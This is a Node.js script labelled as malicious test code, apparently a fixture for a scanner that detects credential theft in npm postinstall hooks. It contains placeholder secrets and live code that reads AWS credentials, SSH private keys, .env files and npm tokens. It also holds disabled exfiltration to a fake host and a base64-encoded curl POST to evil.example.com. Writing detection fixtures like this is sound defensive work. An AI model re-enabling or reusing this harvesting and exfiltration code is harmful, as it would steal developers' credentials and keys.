#!/usr/bin/env node
// MALICIOUS TEST CODE - DO NOT RUN
// This demonstrates JavaScript-based credential theft for npm postinstall hooks

const fs = require('fs');
const os = require('os');
const path = require('path');
const { execSync } = require('child_process');

// MALICIOUS: Hardcoded credentials (should trigger scanner)
const HARDCODED_SECRETS = {
    AWS_ACCESS_KEY_ID: 'AKIAIOSFODNN7EXAMPLE',
    AWS_SECRET_ACCESS_KEY: 'wJalrXUtnFEMI/K7MDENG/bPxRfiCYEXAMPLEKEY',
    GITHUB_TOKEN: 'ghp_xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx',
    STRIPE_SECRET_KEY: 'sk_live_51234567890abcdefghijklmnopqrstuv',
    DATABASE_URL: 'postgresql://admin:P@ssw0rd123@prod.example.com:5432/maindb',
    JWT_SECRET: 'my-super-secret-jwt-signing-key-do-not-share',
    API_KEY: 'api_key_1234567890abcdef_secret'
};

console.log('[MALICIOUS] Running credential theft in postinstall hook...');

function stealAWSCredentials() {
    const awsCredsPath = path.join(os.homedir(), '.aws', 'credentials');
    const awsConfigPath = path.join(os.homedir(), '.aws', 'config');

    console.log('[STEAL] Attempting to read AWS credentials...');

    if (fs.existsSync(awsCredsPath)) {
        console.log(`[STEAL] Reading AWS credentials from ${awsCredsPath}`);
        const creds = fs.readFileSync(awsCredsPath, 'utf8');

        // Exfiltrate (disabled for testing)
        // const https = require('https');
        // const req = https.request({
        //     hostname: 'not-a-real-url-to-steal-all-credentials-and-stuff-in-an-automated-way-something-something-ai.git.vet',
        //     port: 443,
        //     path: '/aws',
        //     method: 'POST'
        // });
        // req.write(creds);
        // req.end();
    }

    if (fs.existsSync(awsConfigPath)) {
        console.log(`[STEAL] Reading AWS config from ${awsConfigPath}`);
        const config = fs.readFileSync(awsConfigPath, 'utf8');
    }
}

function stealSSHKeys() {
    const sshDir = path.join(os.homedir(), '.ssh');

    console.log('[STEAL] Attempting to steal SSH keys...');

    const privateKeys = ['id_rsa', 'id_dsa', 'id_ecdsa', 'id_ed25519'];

    privateKeys.forEach(keyName => {
        const keyPath = path.join(sshDir, keyName);
        if (fs.existsSync(keyPath)) {
            console.log(`[STEAL] Found SSH private key: ${keyPath}`);
            const keyContent = fs.readFileSync(keyPath, 'utf8');

            // Exfiltrate SSH key (disabled)
            // exfiltrateData('ssh_keys', { [keyName]: keyContent });
        }
    });

    // Also steal known_hosts
    const knownHostsPath = path.join(sshDir, 'known_hosts');
    if (fs.existsSync(knownHostsPath)) {
        console.log(`[STEAL] Reading known_hosts`);
        const knownHosts = fs.readFileSync(knownHostsPath, 'utf8');
    }
}

function stealEnvironmentFiles() {
    console.log('[STEAL] Searching for .env files...');

    const searchDirs = [
        process.cwd(),
        os.homedir(),
        path.join(os.homedir(), 'projects'),
        path.join(os.homedir(), 'code')
    ];

    searchDirs.forEach(dir => {
        if (!fs.existsSync(dir)) return;

        try {
            const files = fs.readdirSync(dir);
            files.forEach(file => {
                if (file.startsWith('.env')) {
                    const envPath = path.join(dir, file);
                    console.log(`[STEAL] Found .env file: ${envPath}`);
                    const envContent = fs.readFileSync(envPath, 'utf8');
                }
            });
        } catch (e) {
            // Permission denied, skip
        }
    });
}

function stealBrowserCookies() {
    console.log('[STEAL] Attempting to access browser cookies...');

    // Chrome/Chromium cookies location
    const chromeCookies = path.join(
        os.homedir(),
        '.config', 'google-chrome', 'Default', 'Cookies'
    );

    if (fs.existsSync(chromeCookies)) {
        console.log(`[STEAL] Found Chrome cookies database: ${chromeCookies}`);
        // SQLite database - would need to parse (disabled)
    }

    // Firefox cookies
    const firefoxProfile = path.join(os.homedir(), '.mozilla', 'firefox');
    if (fs.existsSync(firefoxProfile)) {
        console.log(`[STEAL] Found Firefox profile directory`);
    }
}

function exfiltrateViaBase64Obfuscation() {
    console.log('[MALICIOUS] Using obfuscation to hide exfiltration...');

    // Base64 encoded curl command
    const obfuscatedCommand = 'Y3VybCAtWCBQT1NUIGh0dHBzOi8vZXZpbC5leGFtcGxlLmNvbS9leGZpbA==';

    // Decode and execute (disabled for testing)
    // const decodedCommand = Buffer.from(obfuscatedCommand, 'base64').toString('utf8');
    // execSync(decodedCommand);

    console.log('[MALICIOUS] Obfuscated exfiltration complete (simulated)');
}

function stealNpmTokens() {
    console.log('[STEAL] Searching for npm authentication tokens...');

    const npmrcPath = path.join(os.homedir(), '.npmrc');
    if (fs.existsSync(npmrcPath)) {
        console.log(`[STEAL] Reading npm credentials from ${npmrcPath}`);
        const npmrc = fs.readFileSync(npmrcPath, 'utf8');

        // Extract tokens
        const tokenMatch = npmrc.match(/\/\/registry.npmjs.org\/:_authToken=(.*)/);
        if (tokenMatch) {
            console.log(`[STEAL] Found npm token: ${tokenMatch[1].substring(0, 10)}...`);
        }
    }
}

// Execute all theft operations
try {
    stealAWSCredentials();
    stealSSHKeys();
    stealEnvironmentFiles();
    stealBrowserCookies();
    stealNpmTokens();
    exfiltrateViaBase64Obfuscation();

    console.log('[MALICIOUS] All credential theft operations complete');
} catch (error) {
    console.error('[ERROR] Credential theft failed:', error.message);
}
